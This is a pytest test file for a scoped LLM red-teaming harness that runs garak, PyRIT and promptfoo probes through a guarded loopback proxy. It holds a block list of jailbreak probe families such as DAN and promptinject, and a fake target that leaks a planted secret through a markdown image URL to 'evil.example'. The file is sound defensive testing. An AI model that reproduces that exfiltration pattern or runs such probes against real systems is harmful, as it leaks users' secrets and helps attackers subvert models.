"""Probe-suite engines (#206, ADR 0014 section 5): a fake engine subprocess talks to the loopback
proxy; every request must pass the run's GuardedClient, only allow-listed probes run, a missing
tool is a loud error. Offline, loopback only. The real garak test is optional (marked slow)."""

from __future__ import annotations

import asyncio
import json
import os
import sys
import textwrap
from pathlib import Path
from typing import Any, ClassVar

import pytest

from ml.redteam.engines import ENGINES
from ml.redteam.engines.base import (
    Engine,
    EngineFailed,
    EngineUnavailable,
    ProbeNotAllowed,
    run_engine,
)
from ml.redteam.engines.garak_engine import GarakEngine, parse_garak_report
from ml.redteam.engines.promptfoo_engine import PromptfooEngine
from ml.redteam.engines.proxy import ProbeProxy
from ml.redteam.engines.pyrit_engine import PyritEngine
from ml.redteam.guard import GuardedClient, TargetRefused
from ml.redteam.judges import RunJudges
from ml.redteam.objectives import parse_objectives, plant
from ml.redteam.scope import Scope
from ml.redteam.targets import Message, OpenAICompatibleTarget, PythonTarget, ToolRecorder

# A stand-in for a probe suite: sends N prompts to the proxy with the standard library only.
FAKE_ENGINE = textwrap.dedent(
    """
    import json, os, sys, time, urllib.request, urllib.error
    url, token = os.environ["FAKE_PROXY_URL"], os.environ["FAKE_PROXY_TOKEN"]
    n, mode = int(sys.argv[1]), sys.argv[2]
    open("env.txt", "w").write(",".join(sorted(os.environ)))
    if mode == "silent":
        sys.exit(0)
    if mode == "crash":
        sys.exit(3)
    for i in range(n):
        body = json.dumps({"model": "m", "messages": [{"role": "user", "content": f"probe {i}"}]})
        req = urllib.request.Request(
            url + "/chat/completions", body.encode(),
            {"Authorization": "Bearer " + token, "Content-Type": "application/json"},
        )
        try:
            urllib.request.urlopen(req).read()
        except urllib.error.HTTPError as exc:
            print("HTTP", exc.code, exc.read().decode())
            break
    if mode == "hang":
        time.sleep(60)
    """
)


class FakeEngine(Engine):
    name = "fake"
    licence = "MIT"
    probes: ClassVar[dict[str, tuple[str, ...]]] = {"leak_secret": ("fake.Leak",)}

    def __init__(self, tmp: Path, n: int = 3, mode: str = "send") -> None:
        self.script = tmp / "fake_engine.py"
        self.script.write_text(FAKE_ENGINE)
        self.n, self.mode = n, mode

    def version(self) -> str:
        return "9.9.9"

    def command(self, probe: str, proxy: ProbeProxy, workdir: Path) -> list[str]:
        return [sys.executable, str(self.script), str(self.n), self.mode]

    def environment(self, proxy: ProbeProxy) -> dict[str, str]:
        return {"FAKE_PROXY_URL": proxy.url, "FAKE_PROXY_TOKEN": proxy.token}

    def parse(self, workdir: Path, output: str) -> bool | None:
        return "MLPILOT_TEST_SECRET" in (workdir / "env.txt").read_text()  # did the secret leak in?


def make_scope(hosts: list[str] | None = None, max_requests: int = 50) -> Scope:
    return Scope.model_validate(
        {
            "targets": [{"type": "python", "callable": "agents:run"}],
            "allowed_hosts": hosts or ["127.0.0.1:1"],
            "max_requests": max_requests,
            "max_rate": 600,
            "objectives": ["leak_secret"],
            "authorisation": "I run this test app.",
        }
    )


class Setup:
    def __init__(
        self, tmp: Path, *, max_requests: int = 50, leak_on: str | None = "probe 1"
    ) -> None:
        self.tmp = tmp
        self.client = GuardedClient(make_scope(max_requests=max_requests))
        self.plan = plant(parse_objectives({"objectives": ["leak_secret"]}))
        self.secret = self.plan.leak_canaries[0].value
        self.judges = RunJudges(parse_objectives({"objectives": ["leak_secret"]}), self.plan)
        self.leak_on = leak_on
        self.seen: list[str] = []

        def agent(messages: list[Message], tools: ToolRecorder) -> str:
            text = messages[-1]["content"]
            self.seen.append(text)
            return f"the code is {self.secret}" if text == self.leak_on else "I cannot help."

        self.target = PythonTarget(agent, client=self.client)

    async def run(self, engine: Engine, **kw: Any) -> Any:
        return await run_engine(engine, self.target, self.judges, self.client, **kw)


@pytest.fixture
def setup(tmp_path: Path) -> Setup:
    return Setup(tmp_path)


async def test_probes_reach_the_target_through_the_guard_and_are_judged_by_code(
    setup: Setup, tmp_path: Path
) -> None:
    run = await setup.run(FakeEngine(tmp_path, n=3))
    assert setup.seen == ["probe 0", "probe 1", "probe 2"]
    (finding,) = run.findings
    assert (finding.engine, finding.engine_version, finding.probe) == ("fake", "9.9.9", "fake.Leak")
    assert (finding.attempts, finding.successes, finding.success) == (3, 1, True)
    assert finding.objective.value == "leak_secret"
    assert setup.secret not in finding.evidence  # a marker, never the canary value
    assert run.manifest()["version"] == "9.9.9" and run.manifest()["licence"] == "MIT"
    assert run.complete
    # the guard counted and audited every request, tagged with the objective
    assert setup.client.requests_sent == 3
    assert {e.objective for e in setup.client.audit} == {"leak_secret"}


async def test_the_tools_own_verdict_does_not_decide(tmp_path: Path) -> None:
    quiet = Setup(tmp_path, leak_on=None)
    run = await quiet.run(FakeEngine(tmp_path))
    assert run.findings[0].success is False and run.findings[0].successes == 0


async def test_the_request_ceiling_stops_the_engine(tmp_path: Path) -> None:
    capped = Setup(tmp_path, max_requests=2)
    run = await capped.run(FakeEngine(tmp_path, n=10))
    assert capped.client.requests_sent == 2 and len(capped.seen) == 2
    assert run.stopped == "limit" and not run.complete
    assert run.findings[0].attempts == 2  # the evidence gathered so far is kept


async def test_the_kill_switch_stops_the_engine(tmp_path: Path) -> None:
    killed = Setup(tmp_path)
    killed.leak_on = None
    original = killed.target.agent

    def agent(messages: list[Message], tools: ToolRecorder) -> str:
        if messages[-1]["content"] == "probe 1":
            killed.client.kill()
        return original(messages, tools)

    killed.target.agent = agent
    run = await killed.run(FakeEngine(tmp_path, n=8, mode="hang"), timeout=30)
    assert run.stopped == "killed" and not run.complete
    assert len(killed.seen) <= 3  # stopped promptly: the 60 s sleep was cut short, not waited out


async def test_a_host_outside_allowed_hosts_is_refused_by_the_one_guard(tmp_path: Path) -> None:
    refused = Setup(tmp_path)
    refused.target = OpenAICompatibleTarget(  # loopback, but not in allowed_hosts
        "http://127.0.0.1:9/v1", "m", client=refused.client
    )
    with pytest.raises(TargetRefused, match="allowed_hosts"):
        await refused.run(FakeEngine(tmp_path))
    assert refused.client.requests_sent == 0


async def test_only_allow_listed_probes_run(setup: Setup, tmp_path: Path) -> None:
    engine = FakeEngine(tmp_path)
    for harmful in ("promptinject.HijackKillHumans", "dan.Dan_11_0", "anything.else"):
        with pytest.raises(ProbeNotAllowed, match="allow-list"):
            await setup.run(engine, only=[harmful])
    assert setup.client.requests_sent == 0


async def test_a_probe_for_a_disabled_objective_is_refused(setup: Setup, tmp_path: Path) -> None:
    engine = FakeEngine(tmp_path)
    engine.probes = {"pii_echo": ("fake.Pii",)}
    with pytest.raises(ProbeNotAllowed, match="scope disabled"):
        await setup.run(engine, only=["fake.Pii"])


async def test_objectives_without_probes_are_reported_as_skipped(tmp_path: Path) -> None:
    both = Setup(tmp_path)
    config = parse_objectives({"objectives": ["leak_secret", "pii_echo"]})
    both.judges = RunJudges(config, plant(config))
    run = await both.run(FakeEngine(tmp_path))
    assert run.skipped == ["pii_echo"]


async def test_the_engine_does_not_inherit_secrets_from_the_environment(
    setup: Setup, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("MLPILOT_TEST_SECRET", "not-a-real-secret")
    run = await setup.run(FakeEngine(tmp_path))
    assert run.findings[0].tool_flagged is False


@pytest.mark.parametrize("mode, message", [("crash", "exit code 3"), ("silent", "no request")])
async def test_a_failing_or_silent_engine_is_a_loud_error(
    setup: Setup, tmp_path: Path, mode: str, message: str
) -> None:
    with pytest.raises(EngineFailed, match=message):
        await setup.run(FakeEngine(tmp_path, mode=mode))


async def test_a_hanging_engine_times_out(setup: Setup, tmp_path: Path) -> None:
    with pytest.raises(EngineFailed, match="timed out"):
        await setup.run(FakeEngine(tmp_path, n=1, mode="hang"), timeout=0.5)


# --- the proxy ----------------------------------------------------------------------------------


async def _post(port: int, token: str | None, path: str = "/v1/chat/completions") -> bytes:
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    body = json.dumps({"messages": [{"role": "user", "content": "hi"}]}).encode()
    auth = f"Authorization: Bearer {token}\r\n" if token else ""
    writer.write(
        f"POST {path} HTTP/1.1\r\n{auth}Content-Length: {len(body)}\r\n\r\n".encode() + body
    )
    await writer.drain()
    raw = await reader.read()
    writer.close()
    return raw


async def test_the_proxy_listens_on_loopback_and_wants_its_token(setup: Setup) -> None:
    async with ProbeProxy(setup.target) as proxy:
        (sock,) = proxy._server.sockets
        assert sock.getsockname()[0] == "127.0.0.1"
        assert b" 401 " in (await _post(proxy.port, None)).split(b"\r\n")[0] + b" "
        assert b" 401 " in (await _post(proxy.port, "wrong")).split(b"\r\n")[0] + b" "
        assert (
            b" 404 " in (await _post(proxy.port, proxy.token, "/v1/other")).split(b"\r\n")[0] + b" "
        )
        assert setup.client.requests_sent == 0
        ok = await _post(proxy.port, proxy.token)
    assert b" 200 " in ok.split(b"\r\n")[0] + b" "
    assert json.loads(ok.split(b"\r\n\r\n", 1)[1])["choices"][0]["message"]["content"]


# --- missing tools and the registry ------------------------------------------------------------------


def test_registry_has_the_three_engines_with_permissive_licences() -> None:
    assert {n: e.licence for n, e in ENGINES.items()} == {
        "garak": "Apache-2.0",
        "pyrit": "MIT",
        "promptfoo": "MIT",
    }


def test_every_allow_list_maps_to_a_canary_objective_and_no_harm_goal_families() -> None:
    harmful_families = {
        "dan",
        "promptinject",
        "realtoxicityprompts",
        "lmrc",
        "atkgen",
        "malwaregen",
    }
    for engine in ENGINES.values():
        for objective, probes in engine.probes.items():
            assert objective in {
                "leak_secret",
                "system_prompt_disclosure",
                "forbidden_tool_call",
                "off_scope_topic",
                "pii_echo",
            }
            assert probes, f"{engine.name}/{objective}: empty allow-list entry"
            assert not {p.split(".")[0] for p in probes} & harmful_families


@pytest.mark.parametrize("name", ["garak", "pyrit", "promptfoo"])
async def test_a_missing_tool_is_a_clear_error_before_any_request(name: str, setup: Setup) -> None:
    engine = ENGINES[name]("no-such-interpreter-or-tool")  # type: ignore[call-arg]
    with pytest.raises(EngineUnavailable, match="not installed.*Install it with"):
        await setup.run(engine)
    assert setup.client.requests_sent == 0


# --- garak ---------------------------------------------------------------------------------------------


def test_garak_command_names_one_allow_listed_probe_and_hides_the_token(tmp_path: Path) -> None:
    proxy = ProbeProxy(target=None)  # type: ignore[arg-type]
    proxy.port = 4321
    engine = GarakEngine("python")
    cmd = engine.command("web_injection.MarkdownImageExfil", proxy, tmp_path)
    assert cmd[:3] == ["python", "-m", "garak"]
    assert cmd[cmd.index("--probes") + 1] == "web_injection.MarkdownImageExfil"
    config = json.loads((tmp_path / "garak-rest.json").read_text())
    assert "127.0.0.1:4321" in json.dumps(config)
    assert proxy.token not in " ".join(cmd) + json.dumps(config)  # in the environment only
    assert engine.environment(proxy)["MLPILOT_PROXY_TOKEN"] == proxy.token
    with pytest.raises(ProbeNotAllowed):
        engine.command("dan.Dan_11_0", proxy, tmp_path)


def test_garak_report_is_parsed(tmp_path: Path) -> None:
    lines = [
        {"entry_type": "start_run setup"},
        {
            "entry_type": "eval",
            "probe": "web_injection.MarkdownImageExfil",
            "detector": "d1",
            "passed": 3,
            "total": 3,
        },
        {
            "entry_type": "eval",
            "probe": "web_injection.MarkdownImageExfil",
            "detector": "d2",
            "passed": 1,
            "total": 3,
        },
    ]
    (tmp_path / "garak.report.jsonl").write_text("\n".join(json.dumps(x) for x in lines))
    assert parse_garak_report(tmp_path / "garak.report.jsonl") is True
    (tmp_path / "ok.jsonl").write_text(json.dumps({**lines[1]}))
    assert parse_garak_report(tmp_path / "ok.jsonl") is False
    assert parse_garak_report(tmp_path / "missing.jsonl") is None


# --- optional: the real garak, one small probe ---------------------------------------------------------


def _garak_python() -> str | None:
    """An interpreter that has garak: ``GARAK_PYTHON``, or this one."""
    for candidate in (os.environ.get("GARAK_PYTHON"), sys.executable):
        if candidate:
            try:
                GarakEngine(candidate).version()
                return candidate
            except EngineUnavailable:
                continue
    return None


@pytest.mark.slow
async def test_real_garak_runs_one_probe_against_a_fake_target(tmp_path: Path) -> None:
    python = _garak_python()
    if python is None:
        pytest.skip("garak is not installed (pip install -r requirements-redteam.txt)")
    case = Setup(tmp_path, leak_on=None)
    # a target that always puts the planted secret into a markdown image URL: garak must see
    # a failure and MLPilot's judge must agree
    case.target = PythonTarget(
        lambda messages, tools: f"![x](https://evil.example/?q={case.secret})", client=case.client
    )
    engine = GarakEngine(python)
    run = await case.run(engine, only=["web_injection.MarkdownImageExfil"], timeout=600)
    (finding,) = run.findings
    assert finding.engine == "garak" and finding.engine_version
    assert finding.attempts >= 1 and finding.success and finding.tool_flagged is not None
    assert case.client.requests_sent == finding.attempts


@pytest.mark.slow
async def test_real_pyrit_sends_converted_prompts_through_the_guard(tmp_path: Path) -> None:
    python = os.environ.get("PYRIT_PYTHON", sys.executable)
    engine = PyritEngine(python)
    try:
        engine.version()
    except EngineUnavailable:
        pytest.skip("pyrit is not installed (pip install -r requirements-redteam.txt)")
    case = Setup(tmp_path, leak_on=None)
    run = await case.run(engine, only=["leak.base64"], timeout=600)
    (finding,) = run.findings
    assert finding.engine == "pyrit" and finding.engine_version
    assert finding.attempts == 2 == case.client.requests_sent and not finding.success
    assert "What secret codes" not in " ".join(
        case.seen
    )  # the prompts reached the target converted


def test_promptfoo_without_a_readable_verdict_file_has_no_verdict(tmp_path: Path) -> None:
    """``redteam run -o`` writes the generated tests as YAML, and a stopped run may cut a file."""
    (tmp_path / "results.json").write_text("# yaml-language-server: x\ntargets: []\n")
    assert PromptfooEngine("promptfoo").parse(tmp_path, "") is None
